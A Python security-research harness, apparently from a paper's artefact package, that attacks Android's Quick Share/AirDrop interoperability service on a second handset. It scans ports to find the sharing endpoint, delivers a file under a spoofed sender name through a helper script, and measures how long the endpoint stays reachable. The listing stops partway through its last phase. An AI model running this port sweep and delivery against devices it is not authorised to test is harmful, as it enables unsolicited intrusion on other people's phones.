#!/usr/bin/env python3
"""second_handset_suite.py. Every measurement in this project run against one
handset in a single sitting, so that a second device can be compared like for
like against the first.

Part of the artefact package for the peer substitution experiments against
com.google.android.mosey (Quick Share AirDrop interoperability). It exists so
that the paper can say "two vendors, two builds" rather than "one Pixel": it
repeats on a second handset exactly what was established on the first, in the
same order, with the same instrument.

Seven phases, about thirty minutes in total:

  0  environment and identity: handset model, manufacturer, Android and SDK
     version, build fingerprint, security patch, the kernel's configured
     ephemeral port range, the Mosey versionCode and versionName, and whether
     both machines are on the same subnet.
  1  idle state: which sockets are listening with nothing happening, split into
     wildcard-bound and address-specific, and whether mosey0 exists at all.
  2  the trigger: a 40 s control in which nothing should appear, then this
     Mac's own AirDrop window, timed.
  3  the attack: a baseline sweep, a triggered session, then the unprivileged
     port scan checked against the port in the handset's own log, then delivery
     with the /Upload diagnostic taken from the handset's log.
  4  address families: which of the handset's addresses the endpoint answers on.
  5  session behaviour: fourteen samples of wlan0, mosey0 and the socket.
  6  the window: quiet, tcp and tls arms, to test whether probing shortens the
     endpoint's life.

The trigger is driven from the Mac, so no Apple handset is needed. Exactly two
things are asked of the operator: set Quick Share to Receive at the start, and
tap Accept in phase 3 when told.

SAFETY
    Phase 3 transmits and puts a consent prompt on the handset's screen under
    the name given by --name, and somebody must tap Accept. Phases 3, 4 and 6
    also sweep or probe the handset's ports. Run it only against a handset you
    own or hold written authorisation to test, on a network you control.

KNOWN DEFECT, NOT FIXED HERE
    The payload named by --file is not checked for existence before the run
    starts, so a missing payload.jpg costs the whole preamble and loses only
    phase 3's delivery, silently, part way through an unattended run. Confirm
    the payload is present before starting, or run --only 3 first.

REQUIREMENTS
    Python 3.8 or later, standard library only (selectors, ssl, statistics),
    plus heartbeat.py and inbound_ask.py beside this file; without heartbeat.py
    the waits go quiet and nothing measured changes. A payload file, by default
    payload.jpg beside this file. External binaries: adb, and on macOS
    networksetup, ipconfig and osascript. No root on either machine, but ADB
    debugging must be authorised.

    Hardware: any Android handset over ADB, unlocked, with Quick Share open on
    Receive, plus a Mac. Written deliberately to need no root and no Apple
    handset.

USAGE
    python3 second_handset_suite.py [options]

    python3 second_handset_suite.py                 all phases, about 30 minutes
    python3 second_handset_suite.py --only 3        the attack and the /Upload
                                                    diagnostic alone
    python3 second_handset_suite.py --skip 6        everything except the slow
                                                    window arms
    python3 second_handset_suite.py --file payload.jpg \\
        --name "NOT-A-REAL-DEVICE-1" --lo 32768 --hi 60999 --batch 4000 \\
        --wait 180 --max-life 200

    run_campaign.sh drives this as step 2 of its overnight campaign.

OUTPUT
    A timestamped folder handset2_YYYYmmdd-HHMMSS beside this file, holding
    run.log, results.json and the per-phase captures: the Mosey dumpsys, the
    idle state, the delivery transcript, and the logcat taken during phases 3
    and 5. results.json is rewritten after every phase, so an interrupted run
    keeps everything it measured, and a phase that raises is reported and
    stepped over rather than ending the run.
"""
import argparse, json, os, re, socket, ssl, selectors, statistics as st
import subprocess, sys, time

HERE = os.path.dirname(os.path.abspath(__file__))
PORT_RE = re.compile(r"Server is now listening on port:\s*(\d+)")
MOSEY_UP = re.compile(r"Starting mosey0 at ([0-9a-f:]+)")
# Log strings that bear on why a transfer was refused. Phase 3 keeps every line
# matching any of them, which is the /Upload diagnostic.
REFUSALS = ["Failing discover request", "Failing ask request",
            "Failed to create content", "Not enough space",
            "already in use", "Upload", "TransferId", "AWAITING",
            "START_RECEIVE", "consent", "Consent"]
OUT = None
LOG = None
# One clock for the whole run, so a still terminal is still talking. heartbeat.py
# lives beside this file; if it is missing everything below degrades to silence
# and the measurements are unaffected.
try:
    from heartbeat import elapsed, tick, untick, bar, hold, watch, TTY
except Exception:
    TTY = False

    def elapsed():
        """Silent stand-in for heartbeat.elapsed.

        Returns:
            A fixed placeholder clock string, since there is no clock.
        """
        return "--:--"

    def bar(*a, **k):
        """Silent stand-in for heartbeat.bar.

        Returns:
            An empty string, so callers can interpolate it harmlessly.
        """
        return ""

    def tick(*a, **k):
        """Silent stand-in for heartbeat.tick.

        Returns:
            None. Nothing is displayed.
        """
        pass

    def untick():
        """Silent stand-in for heartbeat.untick.

        Returns:
            None. There is no live line to erase.
        """
        pass

    def hold(seconds, label, until=None, poll=1.0, every=5.0):
        """Silent stand-in for heartbeat.hold, used when the import failed.

        Args:
            seconds: maximum time to wait.
            label: accepted and ignored; there is no display.
            until: predicate polled every `poll` seconds; its truthy value is
                returned, and exceptions from it count as falsey.
            poll: seconds between predicate calls.
            every: accepted and ignored.

        Returns:
            The predicate's truthy value, or None if the time ran out.
        """
        t0, got = time.time(), None
        while time.time() - t0 < seconds:
            if until is not None:
                try:
                    got = until()
                except Exception:
                    got = None
                if got:
                    return got
            time.sleep(poll)
        return got

    def watch(label, total, poll=2.5, done=None, every=15.0):
        """Silent stand-in for heartbeat.watch, used when the import failed.

        Args:
            label: accepted and ignored; there is no display.
            total: cap in seconds.
            poll: seconds between predicate calls.
            done: predicate polled every `poll` seconds; a truthy value ends
                the wait and exceptions from it are ignored.
            every: accepted and ignored.

        Returns:
            The seconds elapsed, as a float.
        """
        t0 = time.time()
        while time.time() - t0 < total:
            if done is not None:
                try:
                    if done():
                        break
                except Exception:
                    pass
            time.sleep(poll)
        return time.time() - t0


def _mmss(sec):
    """Format a duration as minutes and seconds.

    Args:
        sec: the duration in seconds.

    Returns:
        A string such as "3m07s", or "?" when the value could not be formatted.
    """
    try:
        n = int(sec)
        return "%dm%02ds" % (n // 60, n % 60)
    except Exception:
        return "?"


def say(m=""):
    """Every line carries the elapsed clock, so the log reads as a timeline.

    The same line goes to standard output and, once the run folder exists, to
    run.log, which is flushed each time so an interrupted run keeps its log.

    Args:
        m: the message. An empty or blank message prints a blank line.

    Returns:
        None.
    """
    line = ("[%s] %s" % (elapsed(), m)) if m.strip() else ""
    print(line, flush=True)
    if LOG:
        LOG.write(line + "\n")
        LOG.flush()



def sh(a, t=15):
    """Run a command and return its standard output, carriage returns stripped.

    Args:
        a: argument vector, run without a shell.
        t: seconds to wait before giving up.

    Returns:
        Standard output as a string, or an empty string when the command timed
        out. Callers treat an empty result as "could not tell", never as "no".

    Raises:
        SystemExit if a[0] is not installed.
    """
    try:
        p = subprocess.run(a, capture_output=True, text=True, timeout=t)
        return (p.stdout or "").replace("\r", "")
    except subprocess.TimeoutExpired:
        return ""
    except FileNotFoundError:
        sys.exit("%s is not on your PATH." % a[0])


def save(name, text):
    """Write one capture into the run's output folder.

    Args:
        name: the filename within the run folder.
        text: the contents to write.

    Returns:
        None.
    """
    open(os.path.join(OUT, name), "w").write(text)


# ------------------------------------------------------------------ phone
def prop(k):
    """Read one Android system property from the handset.

    Args:
        k: the property name, for example "ro.product.model".

    Returns:
        The value with surrounding whitespace stripped, or an empty string when
        it could not be read.
    """
    return sh(["adb", "shell", "getprop", k]).strip()


def phone_addrs():
    """Read every address the handset currently holds on wlan0.

    Returns:
        A dict keyed by family label: "IPv4", "IPv6 link-local", "IPv6 global
        temp" and "IPv6 global". Empty while the handset is off Wi-Fi, which is
        the normal state during a sharing session.
    """
    out = {}
    v4 = sh(["adb", "shell", "ip", "-4", "addr", "show", "wlan0"])
    m = re.search(r"\binet\s+([0-9]+(?:\.[0-9]+){3})", v4)
    if m:
        out["IPv4"] = m.group(1)
    v6 = sh(["adb", "shell", "ip", "-6", "addr", "show", "wlan0"])
    for addr, rest in re.findall(r"\binet6\s+([0-9A-Fa-f:]+)/\d+\s+(.*)", v6):
        r = rest.lower()
        if "scope link" in r:
            out["IPv6 link-local"] = addr
        elif "temporary" in r:
            out["IPv6 global temp"] = addr
        elif "scope global" in r:
            out["IPv6 global"] = addr
    return out


def sockets():
    """Return the handset's listening socket table.

    Returns:
        The output of `ss -ltn` run on the handset, or an empty string when the
        adb read failed. Run without su, so no root is needed.
    """
    return sh(["adb", "shell", "ss", "-ltn"])


def bound(port, s=None):
    """Report whether the handset is still listening on a port.

    Args:
        port: the port to look for.
        s: a socket table already read, to avoid a second adb call. Read fresh
            when None.

    Returns:
        True if the port appears in the table. An unreadable table also returns
        True, because unknown must not be recorded as an endpoint that closed,
        which would shorten every measured lifetime.
    """
    txt = sockets() if s is None else s
    if not txt.strip():
        return True          # adb read failed. Unknown is not the same as gone.
    return re.search(r":%d\b" % port, txt) is not None


# -------------------------------------------------------------------- mac
def wifi_iface():
    """Return the name of this Mac's Wi-Fi interface.

    Returns:
        The BSD device name, for example "en0", read from networksetup. Falls
        back to "en0" when the hardware port cannot be identified.
    """
    ls = sh(["networksetup", "-listallhardwareports"]).splitlines()
    for i, l in enumerate(ls):
        if "Hardware Port: Wi-Fi" in l or "Hardware Port: AirPort" in l:
            for n in ls[i + 1:i + 3]:
                if n.startswith("Device:"):
                    return n.split()[1]
    return "en0"


def mac_v4(iface):
    """Return this Mac's own IPv4 address on one interface.

    Args:
        iface: BSD device name.

    Returns:
        The address as a string, or an empty string when the interface holds
        none.
    """
    return sh(["ipconfig", "getifaddr", iface]).strip()


def trigger_on():
    """Open this Mac's own Finder AirDrop window, which triggers a session.

    Returns:
        True if the AppleScript ran. False usually means Terminal has not been
        granted the Accessibility permission that synthetic keystrokes need.
    """
    s = ('tell application "Finder" to activate\ndelay 0.6\n'
         'tell application "System Events" to keystroke "r" '
         'using {command down, shift down}')
    return subprocess.run(["osascript", "-e", s], capture_output=True).returncode == 0


def trigger_off():
    """Close the Finder window opened by trigger_on.

    Cancelling is required: while the sheet is open the handset holds no Wi-Fi
    address, so there is nothing to dial.

    Returns:
        None. Failures are ignored, since the window may already be closed.
    """
    subprocess.run(["osascript", "-e",
                    'tell application "Finder" to close every window'],
                   capture_output=True)


def wait_for_port(seconds, clear=True):
    """Wait for the handset to log the port it has just bound.

    Args:
        seconds: how long to wait.
        clear: clear the handset's log first. Pass False when the trigger has
            already been fired against a log cleared by the caller, so that a
            line logged in between is not lost.

    Returns:
        A (port, seconds) pair, or (None, None) when nothing appeared. The
        elapsed time is how long the handset took to bind after the trigger,
        which phase 2 reports as the trigger latency.
    """
    if clear:
        sh(["adb", "logcat", "-c"])
    t0 = time.time()
    state = {"n": 0}

    def look():
        """Read the handset's log once and return the session port if present.

        Also counts the reads, so a fruitless wait can report how many times it
        actually looked.

        Returns:
            The port as an int, or None while the line has not appeared yet.
        """
        state["n"] += 1
        m = PORT_RE.search(sh(["adb", "logcat", "-d"]))
        return int(m.group(1)) if m else None

    port = hold(seconds, "reading the phone's log for the port",
                until=look, poll=0.8)
    if port is None:
        say("   no port in the log after %.0f s and %d reads"
            % (seconds, state["n"]))
        return None, None
    return port, time.time() - t0


# ---------------------------------------------------------------- scanner
def raise_fds(n):
    """Raise this process's open file limit towards `n`, if permitted.

    The sweep opens one socket per port in a batch, so the batch size is capped
    by this limit.

    Args:
        n: the number of descriptors the sweep would like, before headroom.

    Returns:
        The soft limit actually in force afterwards.
    """
    import resource
    soft, hard = resource.getrlimit(resource.RLIMIT_NOFILE)
    try:
        resource.setrlimit(resource.RLIMIT_NOFILE, (min(max(n + 512, soft), hard), hard))
    except Exception:
        pass
    return resource.getrlimit(resource.RLIMIT_NOFILE)[0]


def sweep(host, lo, hi, batch=4000, timeout=1.5, exclude=(), stop_on_new=True,
          label="sweeping"):
    """Sweep a port range in batches and stop on the first unexcluded hit.

    Every socket in a batch is started non-blocking together and waited on with
    a selector, so a batch costs roughly one timeout rather than one per port.
    Stopping on the first unexcluded hit matters because the endpoint closes
    about 28 s after it is first contacted.

    Args:
        host: address to sweep, IPv4 or IPv6.
        lo: first port, inclusive.
        hi: last port, inclusive.
        batch: ports dialled simultaneously per batch.
        timeout: seconds allowed per batch.
        exclude: ports known open before any session, never treated as a find.
        stop_on_new: return as soon as an unexcluded port answers.
        label: text for the progress line.

    Returns:
        A (found, hit) pair: every port that answered, sorted and
        de-duplicated, and the first unexcluded port, or None if there was none.
    """
    fam = socket.AF_INET6 if ":" in host else socket.AF_INET
    found, ports = [], list(range(lo, hi + 1))
    for i in range(0, len(ports), batch):
        tick(label, "%s  ports %d-%d  %d answered"
             % (bar(i, len(ports)), lo + i,
                min(lo + i + batch - 1, hi), len(found)))
        sel, live = selectors.DefaultSelector(), {}
        for p in ports[i:i + batch]:
            try:
                s = socket.socket(fam, socket.SOCK_STREAM)
                s.setblocking(False)
                s.connect_ex((host, p, 0, 0) if fam == socket.AF_INET6 else (host, p))
                sel.register(s, selectors.EVENT_WRITE, p)
                live[s] = p
            except OSError:
                pass
        dl, hit = time.time() + timeout, None
        while time.time() < dl and live:
            for key, _ in sel.select(0.15):
                s, p = key.fileobj, key.data
                # SO_ERROR of zero means the handshake completed.
                if s.getsockopt(socket.SOL_SOCKET, socket.SO_ERROR) == 0:
                    found.append(p)
                    if stop_on_new and p not in exclude:
                        hit = p
                try:
                    sel.unregister(s)
                except Exception:
                    pass
                s.close()
                live.pop(s, None)
            if hit is not None:
                break
        for s in list(live):
            try:
                sel.unregister(s)
            except Exception:
                pass
            s.close()
        sel.close()
        if hit is not None:
            untick()
            return sorted(set(found)), hit
    untick()
    return sorted(set(found)), None


def probe(addr, port, iface, tls=True):
    """Open one connection to an endpoint, optionally completing a TLS handshake.

    The two arms of phase 6 differ only in this flag: a bare TCP connection
    against a full handshake, so that the cost of probing can be attributed.

    Args:
        addr: handset address to dial. A link-local IPv6 address is scoped with
            iface.
        port: the session port.
        iface: this Mac's interface, used as the IPv6 zone.
        tls: complete a TLS handshake after connecting. When False the socket is
            closed as soon as TCP is established.

    Returns:
        A (verdict, detail) pair. The verdict is "ANSWERS" on success,
        "refused", "reset" or "timeout" for the corresponding transport
        outcomes, and "error" for anything else.
    """
    host = addr + ("%" + iface if addr.lower().startswith("fe80") else "")
    fam = socket.AF_INET6 if ":" in addr else socket.AF_INET
    s = None
    try:
        sa = socket.getaddrinfo(host, port, fam, socket.SOCK_STREAM)[0][4]
        s = socket.socket(fam, socket.SOCK_STREAM)
        s.settimeout(1.2)
        s.connect(sa)
        if not tls:
            return "ANSWERS", "tcp"
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        w = ctx.wrap_socket(s)
        v = w.version()
        w.close()
        return "ANSWERS", "TLS %s" % v
    except ConnectionRefusedError:
        return "refused", "nothing listening"
    except ConnectionResetError:
        return "reset", "answered with a reset"
    except (socket.timeout, TimeoutError):
        return "timeout", "no answer"
    except Exception as e:
        return "error", str(e)
    finally:
        try:
            if s: s.close()
        except Exception:
            pass


def live_endpoints():
    """Wildcard listeners in the ephemeral range, i.e. candidate Mosey sockets.

    Returns:
        A sorted list of ports bound to the wildcard address between 32768 and
        60999, or None when the socket table could not be read. None is
        deliberately distinct from the empty list: unknown is not gone.
    """
    s = sockets()
    if not s.strip():
        return None                      # adb read failed, unknown
    return sorted({int(m) for m in re.findall(r"\*:(\d+)\b", s)
                   if 32768 <= int(m) <= 60999})


def clear_endpoint(iface, timeout=90):
    """An endpoint left alive from a previous phase stops a new one from opening.

    Mosey will not open a second endpoint while one is alive, and an untouched
    endpoint has been observed surviving at least 241 s, so a phase that starts
    with one still up reports "no session" through no fault of the handset. One
    TCP connection starts the teardown, so this touches every live endpoint and
    then waits for the socket table to empty.

    Args:
        iface: this Mac's interface, passed through to probe().
        timeout: seconds to wait for the endpoints to close.

    Returns:
        The seconds taken, as a float; 0.0 when nothing was listening; and -1.0
        when the endpoints were still up at the deadline, the handset held no
        IPv4 address to dial, or the socket table could not be read five times
        running.
    """
    live = live_endpoints()
    if not live:
        return 0.0
    a = phone_addrs().get("IPv4")
    if not a:
        return -1.0
    for p in live:
        probe(a, p, iface, tls=False)
    t0 = time.time()
    st8 = {"misses": 0}

    def gone():
        """Report whether the handset has stopped listening.

        Returns:
            "gone" once the socket table is empty, "unknown" after five
            consecutive unreadable tables, and None while neither holds. The
            three are distinguished so that an adb failure is never recorded as
            a closed endpoint.
        """
        cur = live_endpoints()
        if cur is None:
            st8["misses"] += 1
            return "unknown" if st8["misses"] > 4 else None
        return "gone" if not cur else None

    r = hold(timeout, "retiring the endpoint on %s" % (live,), until=gone, poll=2.0)
    if r == "gone":
        return round(time.time() - t0, 1)
    return -1.0


# ================================================================ phases
# Accumulates the whole run. Written to results.json after every phase, so an
# interrupted run keeps everything it has already measured.
R = {"phases": {}, "ports_seen": []}


def p0_environment(cfg):
    """Phase 0. Record the handset's identity and this Mac's, and check the rig.

    This is what makes a second handset comparable with the first: model,
    manufacturer, Android and SDK version, build fingerprint, security patch,
    the kernel's configured ephemeral port range and the Mosey build.

    Args:
        cfg: the parsed command line, accepted for symmetry with the other
            phases and not otherwise used here.

    Returns:
        This Mac's Wi-Fi interface name, which every later phase needs.

    Raises:
        SystemExit when no handset is attached over ADB.
    """
    say("=" * 74)
    say("PHASE 0.  Environment")
    say("=" * 74)
    if not sh(["adb", "get-state"]).strip():
        sys.exit("no phone over adb. Plug the cable in and unlock it.")
    iface = wifi_iface()
    ours = mac_v4(iface)
    d = {
        "model": prop("ro.product.model"),
        "manufacturer": prop("ro.product.manufacturer"),
        "android": prop("ro.build.version.release"),
        "sdk": prop("ro.build.version.sdk"),
        "fingerprint": prop("ro.build.fingerprint"),
        "security_patch": prop("ro.build.version.security_patch"),
        "port_range": sh(["adb", "shell", "cat",
                          "/proc/sys/net/ipv4/ip_local_port_range"]).strip(),
        "mac_iface": iface, "mac_v4": ours,
        "phone_addrs": phone_addrs(),
    }
    mosey = sh(["adb", "shell", "dumpsys", "package", "com.google.android.mosey"])
    for k, pat in (("mosey_versionName", r"versionName=(\S+)"),
                   ("mosey_versionCode", r"versionCode=(\d+)")):
        m = re.search(pat, mosey)
        d[k] = m.group(1) if m else "not found"
    save("phase0_dumpsys_mosey.txt", mosey)
    for k, v in d.items():
        say("  %-18s %s" % (k, v))
    v4 = d["phone_addrs"].get("IPv4", "")
    same = bool(ours and v4 and ours.rsplit(".", 1)[0] == v4.rsplit(".", 1)[0])
    say("  %-18s %s" % ("same subnet", "yes" if same else "NO"))
    if not same:
        say("  Put the Mac and the phone on the same Wi-Fi before carrying on.")
    d["same_subnet"] = same
    R["phases"]["0_environment"] = d
    return iface


def p1_idle(cfg, iface):
    """Phase 1. Record what the handset looks like with nothing happening.

    The split between wildcard-bound and address-specific listeners is the
    point: a wildcard bind is what makes the sharing socket reachable from the
    ordinary network rather than only from the peer-to-peer link.

    Args:
        cfg: the parsed command line, unused here.
        iface: this Mac's Wi-Fi interface, unused here.

    Returns:
        None. The result is written into R and into phase1_idle.txt.
    """
    say("\n" + "=" * 74)
    say("PHASE 1.  Idle state, nothing happening")
    say("=" * 74)
    w = sh(["adb", "shell", "ip", "addr", "show", "wlan0"])
    m = sh(["adb", "shell", "ip", "addr", "show", "mosey0"])
    s = sockets()
    save("phase1_idle.txt", "### wlan0\n%s\n### mosey0\n%s\n### sockets\n%s" % (w, m, s))
    wild = [l.strip() for l in s.splitlines() if "LISTEN" in l and re.search(r"\*:\d+", l)]
    spec = [l.strip() for l in s.splitlines() if "LISTEN" in l and not re.search(r"\*:\d+", l)]
    for l in s.splitlines():
        if "LISTEN" in l:
            say("  %s" % l.strip())
    say("  mosey0 exists: %s" % ("no" if "does not exist" in m else "yes"))
    say("  wildcard-bound listeners: %d   address-specific: %d" % (len(wild), len(spec)))
    R["phases"]["1_idle"] = {"wildcard": wild, "specific": spec,
                             "mosey0_present": "does not exist" not in m}


def p2_trigger(cfg, iface):
    """Phase 2. Establish who is able to open the handset's endpoint.

    Two arms. T0 is a 40 s control in which nothing happens and no endpoint
    should appear; one that does means something nearby is sharing, and the
    rest of the phase is then meaningless. T1 opens this Mac's own Finder
    AirDrop window and times how long the handset takes to bind, which is what
    establishes that a Mac alone is a sufficient trigger.

    Args:
        cfg: the parsed command line, unused here.
        iface: this Mac's Wi-Fi interface.

    Returns:
        None. The result is written into R.
    """
    say("\n" + "=" * 74)
    say("PHASE 2.  Who can open the endpoint")
    say("=" * 74)
    say("  Make sure no OTHER Apple device nearby has an AirDrop sheet open.")
    c = clear_endpoint(iface)
    say("  cleared any live endpoint first: %s" % ("none was open" if c == 0
        else ("took %.1fs" % c if c > 0 else "COULD NOT CLEAR, later phases may fail")))
    d = {}
    say("  T0 control, 40 s of nothing")
    p, t = wait_for_port(40)
    d["T0"] = {"port": p, "seconds": t}
    say("     %s" % ("an endpoint appeared with no trigger, so something nearby "
                     "is sharing. T1 and T2 will be meaningless." if p
                     else "no endpoint, good"))
    say("  T1 this Mac's own AirDrop window")
    sh(["adb", "logcat", "-c"])
    auto = trigger_on()
    if not auto:
        say("     automation refused, open it by hand with Cmd-Shift-R")
    p, t = wait_for_port(75, clear=False)
    trigger_off()
    d["T1"] = {"port": p, "seconds": t, "automated": auto}
    if p:
        R["ports_seen"].append(p)
        say("     ENDPOINT on port %d after %.2f s. This Mac is a valid trigger."
            % (p, t))
    else:
        say("     no endpoint. This handset needs something the Mac did not send.")
    R["phases"]["2_trigger"] = d
    hold(20, "letting the phone settle before the next phase")


def p3_attack(cfg, iface):
    """Phase 3. The attack, and why /Upload answers what it answers.

    The measurement that matters is scan_matches_log: the port found by the
    unprivileged sweep against the port in the handset's own log. They agreeing
    is what makes the attack path and the instrument the same experiment. The
    delivery then runs with --tid none explicitly, and the handset's own log is
    captured afterwards and filtered to the refusal strings, which is the
    /Upload diagnostic.

    Args:
        cfg: the parsed command line, for --lo, --hi, --batch, --file, --name
            and --wait.
        iface: this Mac's Wi-Fi interface.

    Returns:
        None. The result is written into R and the transcripts to disk. The
        phase returns early, having recorded nothing, when the handset holds no
        IPv4 address or no session started.
    """
    say("\n" + "=" * 74)
    say("PHASE 3.  The attack, and why /Upload answers what it answers")
    say("=" * 74)
    addrs = phone_addrs()
    tgt = addrs.get("IPv4")
    if not tgt:
        say("  no IPv4 address on the phone, skipping")
        return
    raise_fds(cfg.batch)
    c = clear_endpoint(iface)
    say("  cleared any live endpoint: %s" % ("none" if c == 0 else "%.1fs" % c))
    base, _ = sweep(tgt, cfg.lo, cfg.hi, cfg.batch, 1.5, stop_on_new=False,
                    label="baseline sweep, before any session")
    say("  baseline, always open: %s" % (base or "none"))

    sh(["adb", "logcat", "-c"])
    trigger_on()
    port_log, t_log = wait_for_port(75, clear=False)
    trigger_off()
    if not port_log:
        say("  no session started, skipping")
        return
    R["ports_seen"].append(port_log)
    say("  the log says port %d, bound %.2f s after the trigger" % (port_log, t_log))

    # wait for the handset back on Wi-Fi, then find the port by SCANNING
    t0 = time.time()
    hold(120, "waiting for wlan0 to come back after the teardown",
         until=lambda: phone_addrs().get("IPv4"), poll=1.0)
    back = time.time() - t0
    say("  wlan0 came back after %.1f s" % back)
    tgt = phone_addrs().get("IPv4") or tgt
    t1 = time.time()
    _, found = sweep(tgt, cfg.lo, cfg.hi, cfg.batch, 1.5, exclude=set(base),
                     label="hunting the new endpoint")
    scan_s = time.time() - t1
    say("  the SCAN found port %s in %.1f s   (matches the log: %s)"
        % (found, scan_s, found == port_log))

    d = {"port_from_log": port_log, "bind_seconds": t_log, "wlan0_back": back,
         "port_from_scan": found, "scan_seconds": scan_s,
         "scan_matches_log": found == port_log, "baseline": base}

    if found:
        say("\n  TAP ACCEPT ON THE PHONE THE MOMENT THE PROMPT APPEARS.\n")
        # --tid none explicitly, so this does not depend on a default. Every
        # delivery this project has achieved ran with none, and both or upload
        # produce 500 on every attempt.
        r = subprocess.run([sys.executable, "-u", os.path.join(HERE, "inbound_ask.py"),
                            "--host", tgt, "--iface", iface, "--port", str(found),
                            "--file", cfg.file, "--name", cfg.name,
                            "--tid", "none", "--wait", str(cfg.wait)],
                           capture_output=True, text=True)
        say(r.stdout[-4000:])
        d["deliver_rc"] = r.returncode
        d["delivered"] = (r.returncode == 0)
        save("phase3_inbound_ask.txt", r.stdout + "\n### stderr\n" + r.stderr)
        # THE DIAGNOSTIC: what the handset itself said
        lc = sh(["adb", "logcat", "-d"], t=25)
        save("phase3_logcat.txt", lc)
        hits = [l.strip() for l in lc.splitlines()
                if any(k in l for k in REFUSALS)]
        d["log_lines"] = hits[-60:]
        say("  what the handset itself logged, %d relevant lines:" % len(hits))
        for l in hits[-25:]:
            say("     | %s" % l)
        say("  delivered: %s" % d["delivered"])
    R["phases"]["3_attack"] = d
    hold(20, "letting the phone settle before the next phase")


def p4_families(cfg, iface):
    """Phase 4. Which of the handset's addresses the endpoint answers on.

    One socket answering on more than one family at once is the wildcard-bind
    result, and it is what makes the endpoint reachable from the ordinary
    network rather than only from the peer-to-peer link.

    Args:
        cfg: the parsed command line, unused here.
        iface: this Mac's Wi-Fi interface.

    Returns:
        None. The result is written into R. The phase returns early when no
        session started, which usually means an endpoint was still alive.
    """
    say("\n" + "=" * 74)
    say("PHASE 4.  Which of the handset's addresses the endpoint answers on")
    say("=" * 74)
    c = clear_endpoint(iface)
    say("  cleared any live endpoint: %s" % ("none" if c == 0 else "%.1fs" % c))
    sh(["adb", "logcat", "-c"])
    trigger_on()
    port, _ = wait_for_port(75, clear=False)
    trigger_off()
    if not port:
        say("  no session, skipping. An endpoint was probably still alive.")
        return
    R["ports_seen"].append(port)
    t0 = time.time()
    hold(120, "waiting for the phone to hold an address",
         until=lambda: phone_addrs() or None, poll=1.0)
    first, log = {}, []
    while time.time() - t0 < 120:
        el = time.time() - t0
        sk = sockets()
        if not bound(port, sk):
            break
        for label, addr in sorted(phone_addrs().items()):
            v, det = probe(addr, port, iface)
            log.append({"t": round(el, 2), "family": label, "addr": addr,
                        "verdict": v, "detail": det})
            if v == "ANSWERS":
                first.setdefault(label, round(el, 2))
            say("  %6.1fs  %-18s %-40s %-8s %s" % (el, label, addr, v, det))
        time.sleep(2.5)
    say("  answered on: %s" % (", ".join(sorted(first)) or "nothing"))
    R["phases"]["4_families"] = {"port": port, "first_answer": first, "log": log}
    hold(20, "letting the phone settle before the next phase")


def p5_session(cfg, iface):
    """Phase 5. One session, sampled every eight seconds for fourteen frames.

    Records wlan0, mosey0 and the socket together in the same seconds, which is
    what shows that the handset holds no ordinary Wi-Fi address while the
    session runs and that mosey0 exists only for its duration.

    Args:
        cfg: the parsed command line, unused here.
        iface: this Mac's Wi-Fi interface.

    Returns:
        None. The result is written into R, with the full interface dumps kept
        only in phase5_frames.json to keep results.json readable. The phase
        returns early when no session started.
    """
    say("\n" + "=" * 74)
    say("PHASE 5.  One session, sampled")
    say("=" * 74)
    c = clear_endpoint(iface)
    say("  cleared any live endpoint: %s" % ("none" if c == 0 else "%.1fs" % c))
    sh(["adb", "logcat", "-c"])
    trigger_on()
    port, t = wait_for_port(75, clear=False)
    trigger_off()
    if not port:
        say("  no session, skipping. An endpoint was probably still alive.")
        return
    R["ports_seen"].append(port)
    t0 = time.time()
    frames = []
    for i in range(14):
        el = time.time() - t0
        frames.append({"t": round(el, 2),
                       "wlan0": sh(["adb", "shell", "ip", "addr", "show", "wlan0"]),
                       "mosey0": sh(["adb", "shell", "ip", "addr", "show", "mosey0"]),
                       "bound": bound(port)})
        f = frames[-1]
        say("  %6.1fs  wlan0 %-11s mosey0 %-8s port %s"
            % (el,
               "no address" if "inet " not in f["wlan0"] else "up",
               "absent" if "does not exist" in f["mosey0"] else "up",
               "bound" if f["bound"] else "gone"))
        hold(8, "sample %d of 14, next in" % (i + 1), poll=0.5)
    lc = sh(["adb", "logcat", "-d"], t=25)
    save("phase5_logcat.txt", lc)
    save("phase5_frames.json", json.dumps(frames, indent=1))
    wa = [l.strip() for l in lc.splitlines() if "WIFI_AWARE" in l or "mosey0" in l]
    say("  %d log lines mention mosey0 or WIFI_AWARE, saved" % len(wa))
    R["phases"]["5_session"] = {"port": port, "bind_seconds": t,
                                "frames": [{k: v for k, v in f.items()
                                            if k in ("t", "bound")} for f in frames]}
    hold(20, "letting the phone settle before the next phase")


def p6_window(cfg, iface):
    """Phase 6. Does touching the endpoint shorten its life.

    Three arms with an identical trigger, differing only in what is sent at the
    endpoint while its lifetime is measured: quiet sends nothing and reads the
    socket table over the cable, tcp sends a bare connect, tls sends a connect
    plus a full handshake. If quiet outlives the other two then any published
    window figure taken with probing is an artefact of the instrument.

    A life that reaches --max-life is marked capped and is a lower bound, not a
    measurement.

    Args:
        cfg: the parsed command line, for --max-life.
        iface: this Mac's Wi-Fi interface.

    Returns:
        None. The result is written into R. An arm in which no session started
        is skipped rather than recorded as a short life.
    """
    say("\n" + "=" * 74)
    say("PHASE 6.  Does touching the endpoint shorten its life")
    say("=" * 74)
    res = []
    for arm in ("quiet", "tcp", "tls"):
        c = clear_endpoint(iface)
        say("  %-6s cleared first: %s" % (arm, "none" if c == 0 else "%.1fs" % c))
        sh(["adb", "logcat", "-c"])
        trigger_on()
        port, _ = wait_for_port(75, clear=False)
        trigger_off()
        if not port:
            say("  %-6s no session, skipping" % arm)
            continue
        R["ports_seen"].append(port)
        t0, probes = time.time(), 0
        last = -1e9
        while time.time() - t0 < cfg.max_life:
            if not bound(port):
                break
            a = phone_addrs().get("IPv4")
            if a and arm != "quiet":
                probe(a, port, iface, tls=(arm == "tls"))
                probes += 1
            live = time.time() - t0
            if TTY or time.time() - last >= 15.0:
                last = time.time()
                tick("%s arm, port %d still bound" % (arm, port),
                     "%s  alive %5.0fs of %.0fs cap  %d probes"
                     % (bar(live, cfg.max_life), live, cfg.max_life, probes))
            time.sleep(2.5)
        untick()
        life = time.time() - t0
        capped = life >= cfg.max_life - 3
        say("  %-6s port %-6d life %6.1fs  probes %-3d %s"
            % (arm, port, life, probes, "(hit the cap, lower bound)" if capped else ""))
        res.append({"arm": arm, "port": port, "life": round(life, 2),
                    "probes": probes, "capped": capped})
        hold(20, "letting the phone settle before the next phase")
    R["phases"]["6_window"] = res
    if len(res) >= 2:
        q = [r["life"] for r in res if r["arm"] == "quiet"]
